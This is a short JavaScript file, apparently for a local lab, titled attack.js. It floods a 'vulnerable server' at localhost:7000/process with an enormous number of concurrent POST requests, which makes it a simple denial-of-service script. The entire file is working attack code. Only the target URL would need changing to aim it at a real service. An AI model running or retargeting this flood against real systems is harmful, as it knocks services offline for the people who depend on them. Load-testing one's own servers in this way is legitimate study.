// attack.js
// import fetch from "node-fetch";

// Target URL of the vulnerable server
const TARGET_URL = "http://localhost:7000/process";

// Number of parallel requests
const REQUEST_COUNT = 100000000000;



async function sendRequest(id, delay = 0) {
    const payload = { delay: delay };
    const start = Date.now();
    console.log(`[${id}] Sending request with delay=${delay}`);

    try {
        const response = await fetch(TARGET_URL, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(payload),
        });

        const text = await response.text();
        const duration = Date.now() - start;
        console.log(`[${id}] Received response after ${duration}ms: ${text}`);
    } catch (err) {
        console.error(`[${id}] Request failed:`, err.message);
    }
}

async function runAttack() {
    const promises = [];
    for (let i = 1; i <= REQUEST_COUNT; i++) {


        promises.push(sendRequest(i));

    }
    await Promise.all(promises);
}

runAttack();
